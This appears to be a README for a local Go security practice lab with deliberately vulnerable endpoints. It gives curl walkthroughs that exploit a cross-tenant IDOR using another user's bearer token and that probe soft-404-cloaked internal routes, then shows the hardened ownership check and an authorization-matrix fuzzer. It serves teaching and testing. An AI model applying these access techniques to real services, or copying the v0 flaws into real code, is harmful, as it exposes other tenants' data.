# Chapter 20 Practice Range: Building Security Tooling in Go

A standalone, loopback-only Go environment reproducing the high-impact security tooling and application vulnerabilities covered in Chapter 20: **Multi-Tenant Insecure Direct Object References (IDOR)** with an **Existence Oracle**, and **Adaptive Probing with Soft-404 Cloaking and Rate Limiting**, paired with Chapter 20's automated tooling defenses: the **Authorization-Matrix Fuzzer** and **Response Classification**.

---

## Quick Start

```bash
# 1. Start the range server on http://127.0.0.1:8620 (loopback only)
go run ./cmd/range

# 2. In another terminal, run the automated exploit proof-of-concept pipeline
./run.sh

# 3. Run the Go test suite (including the automated Authz-Matrix Fuzzer)
go test -v .
```

---

## Challenge Overview

### 1. Multi-Tenant IDOR & Authz Matrix Bypass (`GET /v0/api/documents/{id}` vs `GET /v1/api/documents/{id}`)
- **Vulnerability:** The document API requires authenticated callers via `Authorization: Bearer <token>`, but fails to verify that the requesting principal actually owns the targeted document (`doc.OwnerID == caller.ID`). Bob (Tenant B, token `tok_bob_441`) can directly retrieve Alice's sensitive compliance document `doc_alice_99`.
- **Existence Oracle:** In v0, invalid tokens receive `401 Unauthorized`, non-existent documents receive `404 Not Found`, and foreign documents return `200 OK`. An attacker can systematically enumerate which document IDs exist across all tenants.
- **Exploitation:** Submit a request to `/v0/api/documents/doc_alice_99` with Bob's Bearer token `tok_bob_441`. The API returns Alice's confidential compliance document leaking `FLAG{authz_matrix_fuzzer_discovered_idor_8201}`.
- **Defense (`GET /v1/api/documents/{id}`):** The secure v1 endpoint enforces object ownership:
  ```go
  if !exists || doc.OwnerID != caller.ID {
      // Uniform 404: prevents existence oracle and blocks cross-tenant reads
      w.WriteHeader(http.StatusNotFound)
      json.NewEncoder(w).Encode(map[string]string{"error": "document not found"})
      return
  }
  ```
  Both foreign documents and non-existent documents return a uniform `404 Not Found`.

### 2. Adaptive Probing & Soft-404 Cloaking (`GET /v0/internal/{path}` vs `GET /v1/internal/{path}`)
- **Vulnerability / Cloaking:** Internal administrative interfaces employ "soft-404" cloaking: decoy routes like `/v0/internal/metrics` or `/v0/internal/admin` respond with HTTP `200 OK` but carry a JSON body of `{"error":"not found"}`. Naive scanners that inspect only HTTP status codes will falsely register every non-existent path as valid.
- **Rate-Limiting / Anti-Scanning:** Fast indiscriminate scanning bursts trigger `429 Too Many Requests`. Pacing (using Chapter 20's token bucket rate-limiting principles) is required to sustain probing without being blocked.
- **Exploitation:** Using a paced prober and body-level response classification, identify the real diagnostic report at `/v0/internal/diagnostics`, capturing `FLAG{adaptive_prober_discovered_hidden_admin_1942}`.
- **Defense (`GET /v1/internal/{path}`):** Returns standard RFC HTTP 404 status codes for non-existent routes and uniform error responses.

---

## Manual Reproduction with curl

### Exploit Multi-Tenant IDOR:
```bash
# 1. Verify Bob's access to his own document:
curl -i -H "Authorization: Bearer tok_bob_441" http://127.0.0.1:8620/v0/api/documents/doc_bob_202

# 2. Exploit IDOR: Bob reads Alice's document:
curl -i -H "Authorization: Bearer tok_bob_441" http://127.0.0.1:8620/v0/api/documents/doc_alice_99

# 3. Verify captured flag:
curl -G http://127.0.0.1:8620/verify \
  --data-urlencode "lab=authz" \
  --data-urlencode "flag=FLAG{authz_matrix_fuzzer_discovered_idor_8201}"
```

### Test Ownership Hardening & Uniform 404:
```bash
# Observe 404 Not Found when Bob attempts to read Alice's document:
curl -i -H "Authorization: Bearer tok_bob_441" http://127.0.0.1:8620/v1/api/documents/doc_alice_99

# Observe uniform 404 Not Found for non-existent document (no existence oracle):
curl -i -H "Authorization: Bearer tok_bob_441" http://127.0.0.1:8620/v1/api/documents/doc_nonexistent

# Observe 200 OK when Alice reads her own document:
curl -i -H "Authorization: Bearer tok_alice_101" http://127.0.0.1:8620/v1/api/documents/doc_alice_99
```

### Exploit Adaptive Probing & Soft-404 Cloaking:
```bash
# 1. Observe soft-404 cloaking on decoy route (Status 200 with error body):
curl -i http://127.0.0.1:8620/v0/internal/metrics

# 2. Observe 429 Too Many Requests on unpaced burst:
for i in {1..8}; do curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8620/v0/internal/decoy_$i; done

# 3. Reset rate limiter:
curl -X POST http://127.0.0.1:8620/reset

# 4. Probe real cloaked administrative diagnostics endpoint:
curl -i http://127.0.0.1:8620/v0/internal/diagnostics

# 5. Verify captured flag:
curl -G http://127.0.0.1:8620/verify \
  --data-urlencode "lab=probe" \
  --data-urlencode "flag=FLAG{adaptive_prober_discovered_hidden_admin_1942}"
```

### Test Standard RFC 404 Status Codes:
```bash
# Observe standard RFC HTTP 404 Not Found on v1:
curl -i http://127.0.0.1:8620/v1/internal/metrics

# Observe 200 OK on diagnostics:
curl -i http://127.0.0.1:8620/v1/internal/diagnostics
```

---

## Chapter 20 Tooling Integration

This lab includes an automated **Authorization-Matrix Fuzzer** implementation in [`lab_test.go`](lab_test.go). Run it via:

```bash
go test -v -run TestChapter20AuthzMatrixFuzzer .
```

The fuzzer runs the two-user test across all identities (`alice`, `bob`, and `anonymous`), asserting:
1. Owner $\rightarrow$ Own Resource = `200 OK`
2. Stranger $\rightarrow$ Other Resource = `404 Not Found` (Deny & Cloak)
3. Anonymous $\rightarrow$ Protected Resource = `401 Unauthorized`

In `v0`, the fuzzer automatically detects the cross-tenant IDOR violations. In `v1`, the matrix passes with zero regressions.
